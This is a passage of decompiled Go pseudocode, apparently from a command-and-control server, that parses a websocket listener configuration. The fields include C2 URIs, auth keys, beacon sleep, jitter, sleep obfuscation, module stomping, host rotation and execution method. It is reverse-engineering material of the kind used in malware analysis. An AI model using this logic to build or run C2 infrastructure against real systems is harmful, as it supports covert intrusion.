  __int64 v366; // [rsp+4Ah] [rbp-1F8h]
  __int64 v367; // [rsp+52h] [rbp-1F0h]
  __int64 v368; // [rsp+5Ah] [rbp-1E8h]
  __int64 v369; // [rsp+62h] [rbp-1E0h]
  __int64 v370; // [rsp+6Ah] [rbp-1D8h]
  __int64 v371; // [rsp+72h] [rbp-1D0h]
  __int64 v372; // [rsp+7Ah] [rbp-1C8h]
  __int64 v373; // [rsp+82h] [rbp-1C0h]
  __int64 v374; // [rsp+8Ah] [rbp-1B8h]
  __int64 v375; // [rsp+92h] [rbp-1B0h]
  __int64 v376; // [rsp+9Ah] [rbp-1A8h]
  __int64 v377; // [rsp+A2h] [rbp-1A0h]
  __int64 v378; // [rsp+AAh] [rbp-198h]
  __int64 v379; // [rsp+B2h] [rbp-190h]
  double v380; // [rsp+BAh] [rbp-188h]
  __int64 v381; // [rsp+C2h] [rbp-180h]
  __int64 v382; // [rsp+CAh] [rbp-178h]
  __int64 v383; // [rsp+D2h] [rbp-170h]
  __int64 v384; // [rsp+DAh] [rbp-168h]
  _QWORD *v385; // [rsp+E2h] [rbp-160h]
  _QWORD *v386; // [rsp+EAh] [rbp-158h]
  _QWORD *v387; // [rsp+F2h] [rbp-150h]
  RTYPE *v388; // [rsp+FAh] [rbp-148h]
  RTYPE *v389; // [rsp+102h] [rbp-140h]
  _QWORD *v390; // [rsp+10Ah] [rbp-138h]
  _QWORD *v391; // [rsp+112h] [rbp-130h]
  _QWORD *v392; // [rsp+11Ah] [rbp-128h]
  _QWORD *v393; // [rsp+122h] [rbp-120h]
  _QWORD *v394; // [rsp+12Ah] [rbp-118h]
  _QWORD *v395; // [rsp+132h] [rbp-110h]
  __int64 v396; // [rsp+13Ah] [rbp-108h]
  _QWORD *v397; // [rsp+142h] [rbp-100h]
  __int64 v398; // [rsp+14Ah] [rbp-F8h]
  __int64 v399; // [rsp+152h] [rbp-F0h]
  __int64 v400; // [rsp+15Ah] [rbp-E8h]
  __int64 v401; // [rsp+162h] [rbp-E0h]
  __int64 v402; // [rsp+16Ah] [rbp-D8h]
  __int64 v403; // [rsp+172h] [rbp-D0h]
  _QWORD *v404; // [rsp+17Ah] [rbp-C8h]
  _QWORD *v405; // [rsp+182h] [rbp-C0h]
  _QWORD *v406; // [rsp+18Ah] [rbp-B8h]
  _QWORD *v407; // [rsp+192h] [rbp-B0h]
  __int64 v408; // [rsp+19Ah] [rbp-A8h]
  _QWORD *v409; // [rsp+1A2h] [rbp-A0h]
  __int64 v410; // [rsp+1AAh] [rbp-98h]
  void **v411; // [rsp+1B2h] [rbp-90h]
  void *v412; // [rsp+1BAh] [rbp-88h]
  __int64 v413; // [rsp+1C2h] [rbp-80h]
  char *v414; // [rsp+1CAh] [rbp-78h]
  char *v415; // [rsp+1D2h] [rbp-70h]
  char *v416; // [rsp+1DAh] [rbp-68h]
  char *v417; // [rsp+1E2h] [rbp-60h]
  uint8 *v418; // [rsp+1EAh] [rbp-58h]
  uint8 *v419; // [rsp+1F2h] [rbp-50h]
  __int64 v420; // [rsp+1FAh] [rbp-48h]
  __int64 v421; // [rsp+202h] [rbp-40h]
  __int128 v422; // [rsp+20Ah] [rbp-38h] BYREF
  __int128 v423; // [rsp+21Ah] [rbp-28h]
  __int128 v424; // [rsp+22Ah] [rbp-18h]
  __int64 v425; // [rsp+24Ah] [rbp+8h]
  __int64 v426; // [rsp+252h] [rbp+10h]
  __int64 v427; // [rsp+252h] [rbp+10h]
  __int64 v428; // [rsp+25Ah] [rbp+18h]
  __int64 v429; // [rsp+25Ah] [rbp+18h]
  `github.com/gorilla/websocket.Conn` *v430; // [rsp+262h] [rbp+20h]
  `github.com/gorilla/websocket.Conn` *v431; // [rsp+262h] [rbp+20h]
  __int64 v432; // [rsp+26Ah] [rbp+28h]
  `[1]string` *`p_[1]string`; // 0:rax.8
  `[1]string` *v434; // 0:rax.8
  $F4CF950C62AA5820B26F0A735639DC5D *v435; // 0:rax.8
  `struct { F uintptr; .autotmp_143 string }` *v436; // 0:rax.8
  __QWORD__BYTE v437; // 0:kr30_16.16
  __QWORD__BYTE v438; // 0:kr40_16.16
  __QWORD__BYTE v439; // 0:kr50_16.16
  __QWORD__BYTE v440; // 0:kr60_16.16
  __QWORD__BYTE v441; // 0:kr70_16.16
  __QWORD__BYTE v442; // 0:kr80_16.16
  __QWORD__BYTE v443; // 0:kr90_16.16
  __QWORD__BYTE v444; // 0:krA0_16.16
  __QWORD__BYTE v445; // 0:krB0_16.16
  __QWORD__BYTE v446; // 0:krC0_16.16
  __QWORD__BYTE v447; // 0:krD0_16.16
  __QWORD__BYTE v448; // 0:krE0_16.16
  __QWORD__BYTE v449; // 0:krF0_16.16
  __QWORD__BYTE v450; // 0:kr100_16.16
  __QWORD__BYTE v451; // 0:kr110_16.16
  __QWORD__BYTE v452; // 0:kr170_16.16
  __QWORD__BYTE v453; // 0:kr180_16.16
  _2__QWORDs v454; // 0:kr190_16.16

  while ( (unsigned __int64)&v365 <= *(_QWORD *)(v5 + 16) )
  {
    v425 = a1;
    v427 = a2;
    v429 = a3;
    v431 = a4;
    v432 = a5;
    runtime.morestack_noctxt(a1);
    a1 = v425;
    a2 = v427;
    a3 = v429;
    a4 = v431;
    a5 = v432;
  }
  v428 = a3;
  v426 = a2;
  v430 = a4;
  v421 = a5;
  v382 = a1;
  v383 = runtime.makemap_small(a1);
  v6 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v383, "access", 6);
  *v6 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v7 = (void *)v6[1];
    *runtime.gcWriteBarrier1() = v7;
  }
  v6[1] = &unk_B2D6C8;
  v8 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v383, "status", 6);
  *v8 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v9 = (void *)v8[1];
    *runtime.gcWriteBarrier1() = v9;
  }
  v8[1] = &unk_B2D6C0;
  v420 = runtime.convT64(v382);
  v10 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v383, "task", 4);
  *v10 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v12 = runtime.gcWriteBarrier2();
    v11 = v420;
    *v12 = (void *)v420;
    v12[1] = (void *)v10[1];
  }
  else
  {
    v11 = v420;
  }
  v10[1] = v11;
  if ( !main.verify_http_listener_fields(v421) )
    return main.write_websocket(v430, v383);
  v13 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v421, "listener", 8);
  if ( (RTYPE *)*v13 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*v13, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v419 = (uint8 *)v13[1];
  v14 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v419, "listener_name", 13);
  if ( (RTYPE *)*v14 != &RTYPE_string )
    runtime.panicdottypeE(*v14, &RTYPE_string, &`RTYPE_interface {}`);
  v15 = v14[1];
  if ( *(__int64 *)(v15 + 8) > 256 )
    return main.write_websocket(v430, v383);
  v402 = strings.Replace(1, &unk_90F028, v15, &unk_910A68, 1, -1);
  v366 = v16;
  v17 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v419, "host", 4);
  if ( (RTYPE *)*v17 != &RTYPE_string )
    runtime.panicdottypeE(*v17, &RTYPE_string, &`RTYPE_interface {}`);
  v18 = (__int64 *)v17[1];
  v19 = v18[1];
  v20 = *v18;
  if ( v19 > 256 )
    return main.write_websocket(v430, v383);
  v368 = v19;
  v408 = v20;
  v21 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v419, "obfsleep", 8);
  if ( (RTYPE *)*v21 != &RTYPE_string )
    runtime.panicdottypeE(*v21, &RTYPE_string, &`RTYPE_interface {}`);
  v22 = (__int64 *)v21[1];
  v23 = v22[1];
  v24 = *v22;
  if ( v23 > 256 )
    return main.write_websocket(v430, v383);
  v365 = v23;
  v400 = v24;
  v25 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v419, "data_encoding", 13);
  if ( (RTYPE *)*v25 != &RTYPE_string )
    runtime.panicdottypeE(*v25, &RTYPE_string, &`RTYPE_interface {}`);
  v26 = (__int64 *)v25[1];
  v27 = v26[1];
  v28 = *v26;
  if ( v27 > 256 )
    return main.write_websocket(v430, v383);
  v372 = v27;
  v410 = v28;
  v29 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v419, "port", 4);
  if ( (RTYPE *)*v29 != &RTYPE_string )
    runtime.panicdottypeE(*v29, &RTYPE_string, &`RTYPE_interface {}`);
  v30 = (__int64 *)v29[1];
  v31 = v30[1];
  v32 = *v30;
  if ( v31 > 256 )
    return main.write_websocket(v430, v383);
  v363 = v31;
  v398 = v32;
  v33 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v419, "os_type", 7);
  if ( (RTYPE *)*v33 != &RTYPE_string )
    runtime.panicdottypeE(*v33, &RTYPE_string, &`RTYPE_interface {}`);
  v34 = (__int64 *)v33[1];
  v35 = v34[1];
  v36 = *v34;
  if ( v35 > 256 )
    return main.write_websocket(v430, v383);
  v364 = v35;
  v399 = v36;
  v37 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v419, "rotational_host", 15);
  if ( (RTYPE *)*v37 != &RTYPE_string )
    runtime.panicdottypeE(*v37, &RTYPE_string, &`RTYPE_interface {}`);
  v38 = (__int64 *)v37[1];
  v39 = v38[1];
  v40 = *v38;
  if ( v39 > 256 )
    return main.write_websocket(v430, v383);
  v362 = v39;
  v396 = v40;
  v41 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v419, "useragent", 9);
  if ( (RTYPE *)*v41 != &RTYPE_string )
    runtime.panicdottypeE(*v41, &RTYPE_string, &`RTYPE_interface {}`);
  v42 = (__int64 *)v41[1];
  v43 = v42[1];
  v44 = *v42;
  if ( v43 > 256 )
    return main.write_websocket(v430, v383);
  v357 = v43;
  v384 = v44;
  if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v419, "sleep", 5)._1 != 0 )
  {
    if ( *(RTYPE **)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v419, "sleep", 5) == &RTYPE_float64 )
    {
      v46 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v419, "sleep", 5);
      if ( *(RTYPE **)v46 != &RTYPE_float64 )
        runtime.panicdottypeE(*(_QWORD *)v46, &RTYPE_float64, &`RTYPE_interface {}`);
      v45 = (__int64)**(double **)(v46 + 8);
    }
    else
    {
      v45 = 60;
    }
  }
  else
  {
    v45 = 60;
  }
  v369 = v45;
  if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v419, "jitter", 6)._1 != 0 )
  {
    if ( *(RTYPE **)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v419, "jitter", 6) == &RTYPE_float64 )
    {
      v48 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v419, "jitter", 6);
      if ( *(RTYPE **)v48 != &RTYPE_float64 )
        runtime.panicdottypeE(*(_QWORD *)v48, &RTYPE_float64, &`RTYPE_interface {}`);
      v47 = (__int64)**(double **)(v48 + 8);
    }
    else
    {
      v47 = 40;
    }
  }
  else
  {
    v47 = 40;
  }
  v370 = v47;
  if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v419, "delay_exec", 10)._1 != 0 )
  {
    if ( *(RTYPE **)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v419, "delay_exec", 10) == &RTYPE_float64 )
    {
      v50 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v419, "delay_exec", 10);
      if ( *(RTYPE **)v50 != &RTYPE_float64 )
        runtime.panicdottypeE(*(_QWORD *)v50, &RTYPE_float64, &`RTYPE_interface {}`);
      v49 = (__int64)**(double **)(v50 + 8);
    }
    else
    {
      v49 = 200;
    }
  }
  else
  {
    v49 = 200;
  }
  v371 = v49;
  v51 = (__int64 *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v419, "c2_uri", 6);
  v412 = (void *)v51[1];
  v375 = *v51;
  v52 = (__int64 *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v419, "c2_authkeys", 11);
  v378 = *v52;
  v413 = v52[1];
  v53 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v419, &unk_84C0FF, 3);
  if ( *(RTYPE **)v53 != &RTYPE_bool )
    runtime.panicdottypeE(*(_QWORD *)v53, &RTYPE_bool, &`RTYPE_interface {}`);
  v382 = **(unsigned __int8 **)(v53 + 8);
  v54 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v419, "die_offline", 11);
  if ( *(RTYPE **)v54 != &RTYPE_bool )
    runtime.panicdottypeE(*(_QWORD *)v54, &RTYPE_bool, &`RTYPE_interface {}`);
  v381 = **(unsigned __int8 **)(v54 + 8);
  v55 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v419, "is_random", 9);
  if ( *(RTYPE **)v55 != &RTYPE_bool )
    runtime.panicdottypeE(*(_QWORD *)v55, &RTYPE_bool, &`RTYPE_interface {}`);
  v356 = **(_BYTE **)(v55 + 8);
  v56 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v419, "auth_type", 9);
  if ( *(RTYPE **)v56 != &RTYPE_bool )
    runtime.panicdottypeE(*(_QWORD *)v56, &RTYPE_bool, &`RTYPE_interface {}`);
  v355 = **(_BYTE **)(v56 + 8);
  v57 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v419, "auth_count", 10);
  if ( *(RTYPE **)v57 != &RTYPE_float64 )
    runtime.panicdottypeE(*(_QWORD *)v57, &RTYPE_float64, &`RTYPE_interface {}`);
  v380 = **(double **)(v57 + 8);
  v418 = (uint8 *)main.interface2slice(v375, (__int64)v412);
  v376 = v58;
  v377 = v59;
  v403 = runtime.makemap(&`RTYPE_map[string]interface {}`, 15, 0);
  v420 = runtime.convTstring(v408, v368);
  v60 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "host", 4);
  *v60 = &RTYPE_string;
  v417 = (char *)&unk_B2D6C0 + 8 * v382;
  v416 = (char *)&unk_B2D6C0 + 8 * v355;
  v415 = (char *)&unk_B2D6C0 + 8 * v356;
  v414 = (char *)&unk_B2D6C0 + 8 * v381;
  if ( dword_B89DB0 != 0 )
  {
    v62 = runtime.gcWriteBarrier2();
    v61 = v420;
    *v62 = (void *)v420;
    v62[1] = (void *)v60[1];
  }
  else
  {
    v61 = v420;
  }
  v60[1] = v61;
  v420 = runtime.convTstring(v398, v363);
  v63 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "port", 4);
  *v63 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v65 = runtime.gcWriteBarrier2();
    v64 = v420;
    *v65 = (void *)v420;
    v65[1] = (void *)v63[1];
  }
  else
  {
    v64 = v420;
  }
  v63[1] = v64;
  v420 = runtime.convTstring(v399, v364);
  v66 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "os_type", 7);
  *v66 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v68 = runtime.gcWriteBarrier2();
    v67 = v420;
    *v68 = (void *)v420;
    v68[1] = (void *)v66[1];
  }
  else
  {
    v67 = v420;
  }
  v66[1] = v67;
  v69 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, &unk_84C0FF, 3);
  *v69 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v70 = (void *)v69[1];
    *runtime.gcWriteBarrier1() = v70;
  }
  v69[1] = v417;
  v420 = runtime.convTslice(v418, v376, v377);
  v71 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "c2_uri", 6);
  *v71 = &`RTYPE_[]string`;
  if ( dword_B89DB0 != 0 )
  {
    v73 = runtime.gcWriteBarrier2();
    v72 = v420;
    *v73 = (void *)v420;
    v73[1] = (void *)v71[1];
  }
  else
  {
    v72 = v420;
  }
  v71[1] = v72;
  v74 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "auth_type", 9);
  *v74 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v75 = (void *)v74[1];
    *runtime.gcWriteBarrier1() = v75;
  }
  v74[1] = v416;
  v76 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "is_random", 9);
  *v76 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v77 = (void *)v76[1];
    *runtime.gcWriteBarrier1() = v77;
  }
  v76[1] = v415;
  v420 = runtime.convTstring(v396, v362);
  v78 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "rotational_host", 15);
  *v78 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v80 = runtime.gcWriteBarrier2();
    v79 = v420;
    *v80 = (void *)v420;
    v80[1] = (void *)v78[1];
  }
  else
  {
    v79 = v420;
  }
  v78[1] = v79;
  v420 = runtime.convTstring(v384, v357);
  v81 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "useragent", 9);
  *v81 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v83 = runtime.gcWriteBarrier2();
    v82 = v420;
    *v83 = (void *)v420;
    v83[1] = (void *)v81[1];
  }
  else
  {
    v82 = v420;
  }
  v81[1] = v82;
  v84 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "die_offline", 11);
  *v84 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v85 = (void *)v84[1];
    *runtime.gcWriteBarrier1() = v85;
  }
  v84[1] = v414;
  v420 = runtime.convT64(v369);
  v86 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "sleep", 5);
  *v86 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v88 = runtime.gcWriteBarrier2();
    v87 = v420;
    *v88 = (void *)v420;
    v88[1] = (void *)v86[1];
  }
  else
  {
    v87 = v420;
  }
  v86[1] = v87;
  v420 = runtime.convT64(v370);
  v89 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "jitter", 6);
  *v89 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v91 = runtime.gcWriteBarrier2();
    v90 = v420;
    *v91 = (void *)v420;
    v91[1] = (void *)v89[1];
  }
  else
  {
    v90 = v420;
  }
  v89[1] = v90;
  v420 = runtime.convT64(v371);
  v92 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "delay_exec", 10);
  *v92 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v94 = runtime.gcWriteBarrier2();
    v93 = v420;
    *v94 = (void *)v420;
    v94[1] = (void *)v92[1];
  }
  else
  {
    v93 = v420;
  }
  v92[1] = v93;
  v420 = runtime.convTstring(v400, v365);
  v95 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "obfsleep", 8);
  *v95 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v97 = runtime.gcWriteBarrier2();
    v96 = v420;
    *v97 = (void *)v420;
    v97[1] = (void *)v95[1];
  }
  else
  {
    v96 = v420;
  }
  v95[1] = v96;
  v420 = runtime.convTstring(v410, v372);
  v98 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "data_encoding", 13);
  *v98 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v100 = runtime.gcWriteBarrier2();
    v99 = v420;
    *v100 = (void *)v420;
    v100[1] = (void *)v98[1];
  }
  else
  {
    v99 = v420;
  }
  v98[1] = v99;
  v401 = runtime.makemap(&`RTYPE_map[string]interface {}`, 11, 0);
  v101 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "c2_uri", 6);
  *v101 = v375;
  if ( dword_B89DB0 != 0 )
  {
    v103 = runtime.gcWriteBarrier2();
    v102 = (__int64)v412;
    *v103 = v412;
    v103[1] = (void *)v101[1];
  }
  else
  {
    v102 = (__int64)v412;
  }
  v101[1] = v102;
  v420 = runtime.convTstring(v398, v363);
  v104 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "port", 4);
  *v104 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v106 = runtime.gcWriteBarrier2();
    v105 = v420;
    *v106 = (void *)v420;
    v106[1] = (void *)v104[1];
  }
  else
  {
    v105 = v420;
  }
  v104[1] = v105;
  v107 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, &unk_84C0FF, 3);
  *v107 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v108 = (void *)v107[1];
    *runtime.gcWriteBarrier1() = v108;
  }
  v107[1] = v417;
  v109 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "type", 4);
  *v109 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v110 = (void *)v109[1];
    *runtime.gcWriteBarrier1() = v110;
  }
  v109[1] = &off_910ED0;
  v420 = runtime.convTstring(v384, v357);
  v111 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "useragent", 9);
  *v111 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v113 = runtime.gcWriteBarrier2();
    v112 = v420;
    *v113 = (void *)v420;
    v113[1] = (void *)v111[1];
  }
  else
  {
    v112 = v420;
  }
  v111[1] = v112;
  v114 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "die_offline", 11);
  *v114 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v115 = (void *)v114[1];
    *runtime.gcWriteBarrier1() = v115;
  }
  v114[1] = v414;
  v420 = runtime.convT64(v369);
  v116 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "sleep", 5);
  *v116 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v118 = runtime.gcWriteBarrier2();
    v117 = v420;
    *v118 = (void *)v420;
    v118[1] = (void *)v116[1];
  }
  else
  {
    v117 = v420;
  }
  v116[1] = v117;
  v420 = runtime.convT64(v370);
  v119 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "jitter", 6);
  *v119 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v121 = runtime.gcWriteBarrier2();
    v120 = v420;
    *v121 = (void *)v420;
    v121[1] = (void *)v119[1];
  }
  else
  {
    v120 = v420;
  }
  v119[1] = v120;
  v420 = runtime.convT64(v371);
  v122 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "delay_exec", 10);
  *v122 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v124 = runtime.gcWriteBarrier2();
    v123 = v420;
    *v124 = (void *)v420;
    v124[1] = (void *)v122[1];
  }
  else
  {
    v123 = v420;
  }
  v122[1] = v123;
  v420 = runtime.convTstring(v400, v365);
  v125 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "obfsleep", 8);
  *v125 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v127 = runtime.gcWriteBarrier2();
    v126 = v420;
    *v127 = (void *)v420;
    v127[1] = (void *)v125[1];
  }
  else
  {
    v126 = v420;
  }
  v125[1] = v126;
  v420 = runtime.convTstring(v410, v372);
  v128 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "data_encoding", 13);
  *v128 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v130 = runtime.gcWriteBarrier2();
    v129 = v420;
    *v130 = (void *)v420;
    v130[1] = (void *)v128[1];
  }
  else
  {
    v129 = v420;
  }
  v128[1] = v129;
  v437 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v419, "proxy", 5);
  if ( v437._1 != 0 )
  {
    if ( *(RTYPE **)v437._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v437._0, &RTYPE_string, &`RTYPE_interface {}`);
    v407 = *(_QWORD **)(v437._0 + 8LL);
    v420 = runtime.convTstring(*v407, v407[1]);
    v131 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "proxy", 5);
    *v131 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v133 = runtime.gcWriteBarrier2();
      v132 = v420;
      *v133 = (void *)v420;
      v133[1] = (void *)v131[1];
    }
    else
    {
      v132 = v420;
    }
    v131[1] = v132;
    v420 = runtime.convTstring(*v407, v407[1]);
    v134 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "proxy", 5);
    *v134 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v136 = runtime.gcWriteBarrier2();
      v135 = v420;
      *v136 = (void *)v420;
      v136[1] = (void *)v134[1];
    }
    else
    {
      v135 = v420;
    }
    v134[1] = v135;
  }
  v438 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v419, "proxy_user", 10);
  if ( v438._1 != 0 )
  {
    if ( *(RTYPE **)v438._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v438._0, &RTYPE_string, &`RTYPE_interface {}`);
    v405 = *(_QWORD **)(v438._0 + 8LL);
    v420 = runtime.convTstring(*v405, v405[1]);
    v137 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "proxy_user", 10);
    *v137 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v139 = runtime.gcWriteBarrier2();
      v138 = v420;
      *v139 = (void *)v420;
      v139[1] = (void *)v137[1];
    }
    else
    {
      v138 = v420;
    }
    v137[1] = v138;
    v420 = runtime.convTstring(*v405, v405[1]);
    v140 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "proxy_user", 10);
    *v140 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v142 = runtime.gcWriteBarrier2();
      v141 = v420;
      *v142 = (void *)v420;
      v142[1] = (void *)v140[1];
    }
    else
    {
      v141 = v420;
    }
    v140[1] = v141;
  }
  v439 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v419, "proxy_pass", 10);
  if ( v439._1 != 0 )
  {
    if ( *(RTYPE **)v439._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v439._0, &RTYPE_string, &`RTYPE_interface {}`);
    v406 = *(_QWORD **)(v439._0 + 8LL);
    v420 = runtime.convTstring(*v406, v406[1]);
    v143 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "proxy_pass", 10);
    *v143 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v145 = runtime.gcWriteBarrier2();
      v144 = v420;
      *v145 = (void *)v420;
      v145[1] = (void *)v143[1];
    }
    else
    {
      v144 = v420;
    }
    v143[1] = v144;
    v420 = runtime.convTstring(*v406, v406[1]);
    v146 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "proxy_pass", 10);
    *v146 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v148 = runtime.gcWriteBarrier2();
      v147 = v420;
      *v148 = (void *)v420;
      v148[1] = (void *)v146[1];
    }
    else
    {
      v147 = v420;
    }
    v146[1] = v147;
  }
  v440 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v419, "stomp", 5);
  if ( v440._1 != 0 )
  {
    if ( *(RTYPE **)v440._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v440._0, &RTYPE_string, &`RTYPE_interface {}`);
    v394 = *(_QWORD **)(v440._0 + 8LL);
    v420 = runtime.convTstring(*v394, v394[1]);
    v149 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "stomp", 5);
    *v149 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v151 = runtime.gcWriteBarrier2();
      v150 = v420;
      *v151 = (void *)v420;
      v151[1] = (void *)v149[1];
    }
    else
    {
      v150 = v420;
    }
    v149[1] = v150;
    v420 = runtime.convTstring(*v394, v394[1]);
    v152 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "stomp", 5);
    *v152 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v154 = runtime.gcWriteBarrier2();
      v153 = v420;
      *v154 = (void *)v420;
      v154[1] = (void *)v152[1];
    }
    else
    {
      v153 = v420;
    }
    v152[1] = v153;
  }
  v441 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v419, "exec_method", 11);
  if ( v441._1 != 0 )
  {
    if ( *(RTYPE **)v441._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v441._0, &RTYPE_string, &`RTYPE_interface {}`);
    v385 = *(_QWORD **)(v441._0 + 8LL);
    v420 = runtime.convTstring(*v385, v385[1]);
    v155 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "exec_method", 11);
    *v155 = &RTYPE_string;
